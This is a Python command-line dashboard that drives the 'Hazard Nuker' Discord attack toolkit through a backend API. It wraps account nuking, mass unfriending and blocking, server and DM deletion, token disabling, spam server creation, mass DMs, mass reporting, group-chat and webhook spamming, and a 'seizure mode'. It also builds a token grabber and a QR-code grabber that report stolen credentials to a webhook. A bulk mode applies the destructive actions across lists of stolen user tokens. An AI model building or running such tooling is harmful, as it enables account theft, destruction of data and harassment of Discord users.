#!/usr/bin/env python3
# Dashboard CLI - Unified Control Center
# Gestisce Bot Discord, Hazard Nuker e System Stats

import os
import sys
import requests
from time import sleep
from colorama import Fore, init, Style
from datetime import datetime
import json

# Initialize colorama
init(autoreset=True)

THIS_VERSION = "2.0.0"
API_URL = os.environ.get('BACKEND_URL', 'http://localhost:8001/api')

# Theme functions (same as Hazard.py)
def blackwhite(text):
    os.system("")
    faded = ""
    red = 0
    green = 0
    blue = 0
    for line in text.splitlines():
        faded += (f"\033[38;2;{red};{green};{blue}m{line}\033[0m\n")
        if not red == 255 and not green == 255 and not blue == 255:
            red += 20
            green += 20
            blue += 20
            if red > 255 and green > 255 and blue > 255:
                red = 255
                green = 255
                blue = 255
    return faded

def purplepink(text):
    os.system("")
    faded = ""
    red = 40
    for line in text.splitlines():
        faded += (f"\033[38;2;{red};0;220m{line}\033[0m\n")
        if not red == 255:
            red += 15
            if red > 255:
                red = 255
    return faded

def greenblue(text):
    os.system("")
    faded = ""
    blue = 100
    for line in text.splitlines():
        faded += (f"\033[38;2;0;255;{blue}m{line}\033[0m\n")
        if not blue == 255:
            blue += 15
            if blue > 255:
                blue = 255
    return faded

def pinkred(text):
    os.system("")
    faded = ""
    blue = 255
    for line in text.splitlines():
        faded += (f"\033[38;2;255;0;{blue}m{line}\033[0m\n")
        if not blue == 0:
            blue -= 20
            if blue < 0:
                blue = 0
    return faded

def purpleblue(text):
    os.system("")
    faded = ""
    red = 110
    for line in text.splitlines():
        faded += (f"\033[38;2;{red};0;255m{line}\033[0m\n")
        if not red == 0:
            red -= 15
            if red < 0:
                red = 0
    return faded

def water(text):
    os.system("")
    faded = ""
    green = 10
    for line in text.splitlines():
        faded += (f"\033[38;2;0;{green};255m{line}\033[0m\n")
        if not green == 255:
            green += 15
            if green > 255:
                green = 255
    return faded

def fire(text):
    os.system("")
    faded = ""
    green = 250
    for line in text.splitlines():
        faded += (f"\033[38;2;255;{green};0m{line}\033[0m\n")
        if not green == 0:
            green -= 25
            if green < 0:
                green = 0
    return faded

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def setTitle(title):
    try:
        if os.name == 'nt':
            os.system(f'title {title}')
        else:
            sys.stdout.write(f"\x1b]2;{title}\x07")
    except:
        pass  # Silently fail in non-interactive environments

def getTheme():
    themes = ["hazardous", "dark", "fire", "water", "neon"]
    theme_file = ".dashboard_theme"
    
    if not os.path.exists(theme_file):
        setTheme('hazardous')
        return 'hazardous'
    
    with open(theme_file, 'r') as f:
        text = f.read().strip()
        if not any(s in text for s in themes):
            setTheme('hazardous')
            return 'hazardous'
        return text

def setTheme(new: str):
    theme_file = ".dashboard_theme"
    with open(theme_file, 'w') as f:
        f.write(new)

def banner(theme=None):
    if theme == "dark":
        print(bannerTheme(blackwhite, blackwhite))
    elif theme == "fire":
        print(bannerTheme(fire, fire))
    elif theme == "water":
        print(bannerTheme(water, greenblue))
    elif theme == "neon":
        print(bannerTheme(pinkred, purpleblue))
    else:
        print(f'''{Fore.CYAN}
                            ██████╗  █████╗ ███████╗██╗  ██╗██████╗  ██████╗  █████╗ ██████╗ ██████╗ 
                            ██╔══██╗██╔══██╗██╔════╝██║  ██║██╔══██╗██╔═══██╗██╔══██╗██╔══██╗██╔══██╗
                            ██║  ██║███████║███████╗███████║██████╔╝██║   ██║███████║██████╔╝██║  ██║
                            ██║  ██║██╔══██║╚════██║██╔══██║██╔══██╗██║   ██║██╔══██║██╔══██╗██║  ██║
                            ██████╔╝██║  ██║███████║██║  ██║██████╔╝╚██████╔╝██║  ██║██║  ██║██████╔╝
                            ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ 
                                        {Fore.GREEN}🎮 Unified Control Center v{THIS_VERSION} 🎮{Fore.RESET}
{Fore.WHITE}─────────────────────────────────────────────────────────────────────────────────────────{Fore.RESET}
{Fore.RESET}[{Fore.CYAN}1{Fore.RESET}]{Fore.LIGHTBLACK_EX} 🤖 Discord Bot Manager          |{Fore.RESET}[{Fore.CYAN}4{Fore.RESET}]{Fore.LIGHTBLACK_EX} 📊 System Statistics
{Fore.RESET}[{Fore.CYAN}2{Fore.RESET}]{Fore.LIGHTBLACK_EX} ⚠️  Hazard Nuker Operations     |{Fore.RESET}[{Fore.CYAN}5{Fore.RESET}]{Fore.LIGHTBLACK_EX} 📜 Operation History
{Fore.RESET}[{Fore.CYAN}3{Fore.RESET}]{Fore.LIGHTBLACK_EX} 🔧 Bulk Operations             |{Fore.RESET}[{Fore.CYAN}6{Fore.RESET}]{Fore.RED} ⚙️  Settings
{Fore.WHITE}─────────────────────────────────────────────────────────────────────────────────────────''')

def bannerTheme(type1, type2):
    return type1('''
                            ██████╗  █████╗ ███████╗██╗  ██╗██████╗  ██████╗  █████╗ ██████╗ ██████╗ 
                            ██╔══██╗██╔══██╗██╔════╝██║  ██║██╔══██╗██╔═══██╗██╔══██╗██╔══██╗██╔══██╗
                            ██║  ██║███████║███████╗███████║██████╔╝██║   ██║███████║██████╔╝██║  ██║
                            ██║  ██║██╔══██║╚════██║██╔══██║██╔══██╗██║   ██║██╔══██║██╔══██╗██║  ██║
                            ██████╔╝██║  ██║███████║██║  ██║██████╔╝╚██████╔╝██║  ██║██║  ██║██████╔╝
                            ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ ''')+type2('''
                                        🎮 Unified Control Center v2.0.0 🎮
─────────────────────────────────────────────────────────────────────────────────────────
[1] 🤖 Discord Bot Manager          |[4] 📊 System Statistics
[2] ⚠️  Hazard Nuker Operations     |[5] 📜 Operation History
[3] 🔧 Bulk Operations             |[6] ⚙️  Settings
─────────────────────────────────────────────────────────────────────────────────────────''')

# API Helper functions
def api_get(endpoint):
    try:
        response = requests.get(f"{API_URL}{endpoint}", timeout=5)
        return response.json()
    except Exception as e:
        return {"error": str(e)}

def api_post(endpoint, data):
    try:
        response = requests.post(f"{API_URL}{endpoint}", json=data, timeout=30)
        return response.json()
    except Exception as e:
        return {"error": str(e)}

# Bot Manager Menu
def bot_manager_menu():
    clear()
    setTitle("Bot Manager")
    print(f"{Fore.CYAN}╔════════════════════════════════════════════════════════════════╗{Fore.RESET}")
    print(f"{Fore.CYAN}║{Fore.RESET}                    {Fore.YELLOW}🤖 BOT MANAGER{Fore.RESET}                        {Fore.CYAN}║{Fore.RESET}")
    print(f"{Fore.CYAN}╚════════════════════════════════════════════════════════════════╝{Fore.RESET}\n")
    
    # Get bot status
    status = api_get("/bot/status")
    if "error" not in status:
        is_running = status.get("is_running", False)
        print(f"{Fore.GREEN}Bot Status: {Fore.WHITE}{'🟢 RUNNING' if is_running else '🔴 STOPPED'}{Fore.RESET}\n")
        if is_running:
            config = status.get("config", {})
            print(f"{Fore.CYAN}Current Configuration:{Fore.RESET}")
            print(f"  Channel Name: {Fore.WHITE}{config.get('channel_name', 'N/A')}{Fore.RESET}")
            print(f"  Channel Count: {Fore.WHITE}{config.get('channel_count', 'N/A')}{Fore.RESET}")
            print(f"  Message: {Fore.WHITE}{config.get('reminder_message', 'N/A')[:50]}...{Fore.RESET}\n")
    
    print(f"{Fore.RESET}[{Fore.GREEN}1{Fore.RESET}]{Fore.LIGHTBLACK_EX} Start Bot")
    print(f"{Fore.RESET}[{Fore.GREEN}2{Fore.RESET}]{Fore.LIGHTBLACK_EX} Stop Bot")
    print(f"{Fore.RESET}[{Fore.GREEN}3{Fore.RESET}]{Fore.LIGHTBLACK_EX} Check Status")
    print(f"{Fore.RESET}[{Fore.RED}0{Fore.RESET}]{Fore.LIGHTBLACK_EX} Back to Main Menu\n")
    
    choice = input(f'{Fore.YELLOW}[{Fore.CYAN}>{Fore.YELLOW}]{Fore.RESET} Choose option: ')
    
    if choice == '1':
        clear()
        print(f"{Fore.CYAN}Starting Discord Bot...{Fore.RESET}\n")
        token = input(f"{Fore.CYAN}Discord Bot Token: {Fore.RESET}")
        channel_name = input(f"{Fore.CYAN}Channel Name [testata]: {Fore.RESET}") or "testata"
        channel_count = input(f"{Fore.CYAN}Channel Count [50]: {Fore.RESET}") or "50"
        reminder_msg = input(f"{Fore.CYAN}Reminder Message [⚠️ TESTATA REMINDER ⚠️]: {Fore.RESET}") or "⚠️ TESTATA REMINDER ⚠️"
        
        data = {
            "token": token,
            "channel_name": channel_name,
            "channel_count": int(channel_count),
            "reminder_message": reminder_msg
        }
        
        result = api_post("/bot/start", data)
        if "error" in result:
            print(f"{Fore.RED}❌ Error: {result['error']}{Fore.RESET}")
        else:
            print(f"{Fore.GREEN}✅ Bot started successfully!{Fore.RESET}")
        
        input(f"\n{Fore.GREEN}Press Enter to continue...{Fore.RESET}")
        bot_manager_menu()
        
    elif choice == '2':
        result = api_post("/bot/stop", {})
        if "error" in result:
            print(f"{Fore.RED}❌ Error: {result['error']}{Fore.RESET}")
        else:
            print(f"{Fore.GREEN}✅ Bot stopped successfully!{Fore.RESET}")
        sleep(2)
        bot_manager_menu()
        
    elif choice == '3':
        status = api_get("/bot/status")
        print(f"\n{Fore.CYAN}Full Status:{Fore.RESET}")
        print(json.dumps(status, indent=2))
        input(f"\n{Fore.GREEN}Press Enter to continue...{Fore.RESET}")
        bot_manager_menu()
        
    elif choice == '0':
        main()
    else:
        print(f"{Fore.RED}Invalid option{Fore.RESET}")
        sleep(1)
        bot_manager_menu()

# Hazard Nuker Menu
def hazard_menu():
    clear()
    setTitle("Hazard Nuker")
    print(f"{Fore.RED}╔════════════════════════════════════════════════════════════════╗{Fore.RESET}")
    print(f"{Fore.RED}║{Fore.RESET}                  {Fore.YELLOW}⚠️  HAZARD NUKER{Fore.RESET}                       {Fore.RED}║{Fore.RESET}")
    print(f"{Fore.RED}╚════════════════════════════════════════════════════════════════╝{Fore.RESET}\n")
    
    print(f"{Fore.RESET}[{Fore.RED}1{Fore.RESET}]{Fore.LIGHTBLACK_EX} Nuke Account              |{Fore.RESET}[{Fore.RED}10{Fore.RESET}]{Fore.LIGHTBLACK_EX} Block Friends")
    print(f"{Fore.RESET}[{Fore.RED}2{Fore.RESET}]{Fore.LIGHTBLACK_EX} Unfriend All              |{Fore.RESET}[{Fore.RED}11{Fore.RESET}]{Fore.LIGHTBLACK_EX} Profile Changer")
    print(f"{Fore.RESET}[{Fore.RED}3{Fore.RESET}]{Fore.LIGHTBLACK_EX} Delete/Leave Servers      |{Fore.RESET}[{Fore.RED}12{Fore.RESET}]{Fore.LIGHTBLACK_EX} Token Disabler")
    print(f"{Fore.RESET}[{Fore.RED}4{Fore.RESET}]{Fore.LIGHTBLACK_EX} Spam Create Servers       |{Fore.RESET}[{Fore.RED}13{Fore.RESET}]{Fore.LIGHTBLACK_EX} Create Token Grabber")
    print(f"{Fore.RESET}[{Fore.RED}5{Fore.RESET}]{Fore.LIGHTBLACK_EX} Delete DMs                |{Fore.RESET}[{Fore.RED}14{Fore.RESET}]{Fore.LIGHTBLACK_EX} QR Code Grabber")
    print(f"{Fore.RESET}[{Fore.RED}6{Fore.RESET}]{Fore.LIGHTBLACK_EX} Mass DM                   |{Fore.RESET}[{Fore.RED}15{Fore.RESET}]{Fore.LIGHTBLACK_EX} Mass Report")
    print(f"{Fore.RESET}[{Fore.RED}7{Fore.RESET}]{Fore.LIGHTBLACK_EX} Seizure Mode              |{Fore.RESET}[{Fore.RED}16{Fore.RESET}]{Fore.LIGHTBLACK_EX} GroupChat Spammer")
    print(f"{Fore.RESET}[{Fore.RED}8{Fore.RESET}]{Fore.LIGHTBLACK_EX} Account Info              |{Fore.RESET}[{Fore.RED}17{Fore.RESET}]{Fore.LIGHTBLACK_EX} Webhook Destroyer")
    print(f"{Fore.RESET}[{Fore.RED}9{Fore.RESET}]{Fore.LIGHTBLACK_EX} Token Login               |")
    print(f"{Fore.RESET}[{Fore.YELLOW}0{Fore.RESET}]{Fore.LIGHTBLACK_EX} Back to Main Menu\n")
    
    choice = input(f'{Fore.YELLOW}[{Fore.CYAN}>{Fore.YELLOW}]{Fore.RESET} Choose option: ')
    
    token = None
    if choice in ['1', '2', '3', '4', '5', '6', '7', '8', '9', '10', '11', '12', '15', '16']:
        token = input(f"{Fore.CYAN}Enter User Token (non bot token): {Fore.RESET}")
    
    if choice == '1':
        server_name = input(f"{Fore.CYAN}Server Name: {Fore.RESET}")
        message = input(f"{Fore.CYAN}Message Content: {Fore.RESET}")
        result = api_post("/hazard/nuke-account", {"token": token, "server_name": server_name, "message": message})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '2':
        result = api_post("/hazard/unfriend-all", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '3':
        result = api_post("/hazard/delete-leave-servers", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '4':
        server_name = input(f"{Fore.CYAN}Server Name: {Fore.RESET}")
        count = input(f"{Fore.CYAN}How many servers? [10]: {Fore.RESET}") or "10"
        result = api_post("/hazard/spam-create-servers", {"token": token, "server_name": server_name, "count": int(count)})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '5':
        result = api_post("/hazard/delete-dms", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '6':
        message = input(f"{Fore.CYAN}Message to send: {Fore.RESET}")
        result = api_post("/hazard/mass-dm", {"token": token, "message": message})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '7':
        duration = input(f"{Fore.CYAN}Duration (seconds) [60]: {Fore.RESET}") or "60"
        result = api_post("/hazard/seizure-mode", {"token": token, "duration": int(duration)})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '8':
        result = api_post("/hazard/account-info", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '9':
        result = api_post("/hazard/token-login", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '10':
        result = api_post("/hazard/block-friends", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '11':
        bio = input(f"{Fore.CYAN}New Bio (leave empty to skip): {Fore.RESET}") or None
        display_name = input(f"{Fore.CYAN}New Display Name (leave empty to skip): {Fore.RESET}") or None
        result = api_post("/hazard/profile-changer", {"token": token, "bio": bio, "display_name": display_name})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '12':
        result = api_post("/hazard/token-disable", {"token": token})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '13':
        webhook = input(f"{Fore.CYAN}Webhook URL: {Fore.RESET}")
        filename = input(f"{Fore.CYAN}Filename [grabber]: {Fore.RESET}") or "grabber"
        result = api_post("/hazard/create-token-grabber", {"webhook": webhook, "filename": filename})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '14':
        webhook = input(f"{Fore.CYAN}Webhook URL: {Fore.RESET}")
        result = api_post("/hazard/qr-grabber", {"webhook": webhook})
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '15':
        user_id = input(f"{Fore.CYAN}User ID: {Fore.RESET}")
        guild_id = input(f"{Fore.CYAN}Guild ID: {Fore.RESET}")
        channel_id = input(f"{Fore.CYAN}Channel ID: {Fore.RESET}")
        message_id = input(f"{Fore.CYAN}Message ID: {Fore.RESET}")
        reason = input(f"{Fore.CYAN}Reason: {Fore.RESET}")
        result = api_post("/hazard/mass-report", {
            "token": token, "user_id": user_id, "guild_id": guild_id,
            "channel_id": channel_id, "message_id": message_id, "reason": reason
        })
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '16':
        group_id = input(f"{Fore.CYAN}Group Chat ID: {Fore.RESET}")
        message = input(f"{Fore.CYAN}Message: {Fore.RESET}")
        count = input(f"{Fore.CYAN}How many times? [100]: {Fore.RESET}") or "100"
        result = api_post("/hazard/groupchat-spam", {
            "token": token, "group_id": group_id, "message": message, "count": int(count)
        })
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '17':
        webhook = input(f"{Fore.CYAN}Webhook URL: {Fore.RESET}")
        message = input(f"{Fore.CYAN}Message: {Fore.RESET}")
        count = input(f"{Fore.CYAN}How many times? [100]: {Fore.RESET}") or "100"
        result = api_post("/hazard/webhook-destroyer", {
            "webhook": webhook, "message": message, "count": int(count)
        })
        print(f"\n{Fore.GREEN if result.get('success') else Fore.RED}Result: {result}{Fore.RESET}")
        
    elif choice == '0':
        main()
        return
    else:
        print(f"{Fore.RED}Invalid option{Fore.RESET}")
        sleep(1)
        hazard_menu()
        return
    
    input(f"\n{Fore.GREEN}Press Enter to continue...{Fore.RESET}")
    hazard_menu()

# Bulk Operations Menu
def bulk_operations_menu():
    clear()
    setTitle("Bulk Operations")
    print(f"{Fore.MAGENTA}╔════════════════════════════════════════════════════════════════╗{Fore.RESET}")
    print(f"{Fore.MAGENTA}║{Fore.RESET}                  {Fore.YELLOW}🔧 BULK OPERATIONS{Fore.RESET}                     {Fore.MAGENTA}║{Fore.RESET}")
    print(f"{Fore.MAGENTA}╚════════════════════════════════════════════════════════════════╝{Fore.RESET}\n")
    
    print(f"{Fore.RESET}[{Fore.MAGENTA}1{Fore.RESET}]{Fore.LIGHTBLACK_EX} Mass Token Operations (Multiple tokens)")
    print(f"{Fore.RESET}[{Fore.MAGENTA}2{Fore.RESET}]{Fore.LIGHTBLACK_EX} Scheduled Operations (Run at specific time)")
    print(f"{Fore.RESET}[{Fore.MAGENTA}3{Fore.RESET}]{Fore.LIGHTBLACK_EX} Batch Webhook Operations")
    print(f"{Fore.RESET}[{Fore.YELLOW}0{Fore.RESET}]{Fore.LIGHTBLACK_EX} Back to Main Menu\n")
    
    choice = input(f'{Fore.YELLOW}[{Fore.CYAN}>{Fore.YELLOW}]{Fore.RESET} Choose option: ')
    
    if choice == '1':
        print(f"\n{Fore.CYAN}Enter USER tokens (one per line, empty line to finish):{Fore.RESET}")
        tokens = []
        while True:
            token = input()
            if not token:
                break
            tokens.append(token)
        
        if tokens:
            print(f"\n{Fore.CYAN}Select operation:{Fore.RESET}")
            print("1. Unfriend All")
            print("2. Delete/Leave Servers")
            print("3. Block Friends")
            op = input(f"{Fore.YELLOW}Choice: {Fore.RESET}")
            
            endpoint_map = {
                '1': '/hazard/unfriend-all',
                '2': '/hazard/delete-leave-servers',
                '3': '/hazard/block-friends'
            }
            
            if op in endpoint_map:
                print(f"\n{Fore.YELLOW}Executing bulk operation...{Fore.RESET}\n")
                for i, token in enumerate(tokens, 1):
                    print(f"{Fore.CYAN}[{i}/{len(tokens)}] Processing token...{Fore.RESET}")
                    result = api_post(endpoint_map[op], {"token": token})
                    status = f"{Fore.GREEN}✅ Success" if result.get('success') else f"{Fore.RED}❌ Failed"
                    print(f"  {status}: {result.get('message', result.get('error', ''))}{Fore.RESET}")
                    sleep(1)
    
    elif choice == '2':
        print(f"{Fore.YELLOW}Scheduled operations feature coming soon!{Fore.RESET}")
        sleep(2)
    
    elif choice == '3':
        print(f"{Fore.YELLOW}Batch webhook operations feature coming soon!{Fore.RESET}")
        sleep(2)
    
    elif choice == '0':
        main()
        return
    else:
        print(f"{Fore.RED}Invalid option{Fore.RESET}")
        sleep(1)
    
    input(f"\n{Fore.GREEN}Press Enter to continue...{Fore.RESET}")
    bulk_operations_menu()

# System Statistics Menu
def system_stats_menu():
    clear()
    setTitle("System Statistics")
    print(f"{Fore.BLUE}╔════════════════════════════════════════════════════════════════╗{Fore.RESET}")
    print(f"{Fore.BLUE}║{Fore.RESET}                  {Fore.YELLOW}📊 SYSTEM STATS{Fore.RESET}                        {Fore.BLUE}║{Fore.RESET}")
    print(f"{Fore.BLUE}╚════════════════════════════════════════════════════════════════╝{Fore.RESET}\n")
    
    # Bot status
    bot_status = api_get("/bot/status")
    print(f"{Fore.CYAN}🤖 Discord Bot:{Fore.RESET}")
    if "error" not in bot_status:
        is_running = bot_status.get("is_running", False)
        print(f"   Status: {Fore.GREEN if is_running else Fore.RED}{'Running' if is_running else 'Stopped'}{Fore.RESET}")
    else:
        print(f"   Status: {Fore.RED}Error fetching status{Fore.RESET}")
    
    print(f"\n{Fore.CYAN}📡 API Connection:{Fore.RESET}")
    print(f"   URL: {Fore.WHITE}{API_URL}{Fore.RESET}")
    print(f"   Status: {Fore.GREEN}Connected{Fore.RESET}")
    
    print(f"\n{Fore.CYAN}📅 Current Time:{Fore.RESET}")
    print(f"   {Fore.WHITE}{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{Fore.RESET}")
    
    print(f"\n{Fore.CYAN}💾 Dashboard Version:{Fore.RESET}")
    print(f"   {Fore.WHITE}v{THIS_VERSION}{Fore.RESET}")
    
    input(f"\n{Fore.GREEN}Press Enter to continue...{Fore.RESET}")
    main()

# Operation History Menu
def operation_history_menu():
    clear()
    setTitle("Operation History")
    print(f"{Fore.GREEN}╔════════════════════════════════════════════════════════════════╗{Fore.RESET}")
    print(f"{Fore.GREEN}║{Fore.RESET}                {Fore.YELLOW}📜 OPERATION HISTORY{Fore.RESET}                    {Fore.GREEN}║{Fore.RESET}")
    print(f"{Fore.GREEN}╚════════════════════════════════════════════════════════════════╝{Fore.RESET}\n")
    
    print(f"{Fore.YELLOW}Operation history feature coming soon!{Fore.RESET}")
    print(f"\n{Fore.LIGHTBLACK_EX}This will show:{Fore.RESET}")
    print("  - Recent operations executed")
    print("  - Success/failure status")
    print("  - Timestamps")
    print("  - User tokens used (masked)")
    
    input(f"\n{Fore.GREEN}Press Enter to continue...{Fore.RESET}")
    main()

# Settings Menu
def settings_menu():
    clear()
    setTitle("Settings")
    current_theme = getTheme()
    
    print(f"{Fore.CYAN}╔════════════════════════════════════════════════════════════════╗{Fore.RESET}")
    print(f"{Fore.CYAN}║{Fore.RESET}                        {Fore.YELLOW}⚙️  SETTINGS{Fore.RESET}                         {Fore.CYAN}║{Fore.RESET}")
    print(f"{Fore.CYAN}╚════════════════════════════════════════════════════════════════╝{Fore.RESET}\n")
    
    print(f"{Fore.GREEN}Current Theme: {Fore.WHITE}{current_theme.upper()}{Fore.RESET}\n")
    
    print(f"{Fore.RESET}[{Fore.GREEN}1{Fore.RESET}]{Fore.LIGHTBLACK_EX} Hazardous Theme (Default - Cyan/Green)")
    print(f"{Fore.RESET}[{Fore.GREEN}2{Fore.RESET}]{Fore.LIGHTBLACK_EX} Dark Theme (Black/White)")
    print(f"{Fore.RESET}[{Fore.GREEN}3{Fore.RESET}]{Fore.LIGHTBLACK_EX} Fire Theme (Red/Orange)")
    print(f"{Fore.RESET}[{Fore.GREEN}4{Fore.RESET}]{Fore.LIGHTBLACK_EX} Water Theme (Blue/Cyan)")
    print(f"{Fore.RESET}[{Fore.GREEN}5{Fore.RESET}]{Fore.LIGHTBLACK_EX} Neon Theme (Pink/Purple)")
    print(f"{Fore.RESET}[{Fore.RED}0{Fore.RESET}]{Fore.LIGHTBLACK_EX} Back to Main Menu\n")
    
    choice = input(f'{Fore.YELLOW}[{Fore.CYAN}>{Fore.YELLOW}]{Fore.RESET} Choose option: ')
    
    theme_map = {
        '1': 'hazardous',
        '2': 'dark',
        '3': 'fire',
        '4': 'water',
        '5': 'neon'
    }
    
    if choice in theme_map:
        setTheme(theme_map[choice])
        print(f"{Fore.GREEN}✓ Theme changed to {theme_map[choice].upper()}{Fore.RESET}")
        sleep(1)
        main()
    elif choice == '0':
        main()
    else:
        print(f"{Fore.RED}Invalid option{Fore.RESET}")
        sleep(1)
        settings_menu()

# Main Menu
def main():
    clear()
    setTitle(f"Dashboard v{THIS_VERSION}")
    
    theme = getTheme()
    banner(theme)
    
    print(f"\n{Fore.YELLOW}[CLI DASHBOARD] Unified Control Center{Fore.RESET}")
    print(f"{Fore.CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Fore.RESET}\n")
    
    choice = input(f'{Fore.YELLOW}[{Fore.CYAN}>{Fore.YELLOW}]{Fore.RESET} Choose option: ')
    
    if choice == '1':
        bot_manager_menu()
    elif choice == '2':
        hazard_menu()
    elif choice == '3':
        bulk_operations_menu()
    elif choice == '4':
        system_stats_menu()
    elif choice == '5':
        operation_history_menu()
    elif choice == '6':
        settings_menu()
    else:
        print(f"{Fore.RED}Invalid option{Fore.RESET}")
        sleep(1)
        main()

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}Exiting Dashboard...{Fore.RESET}")
        sys.exit(0)
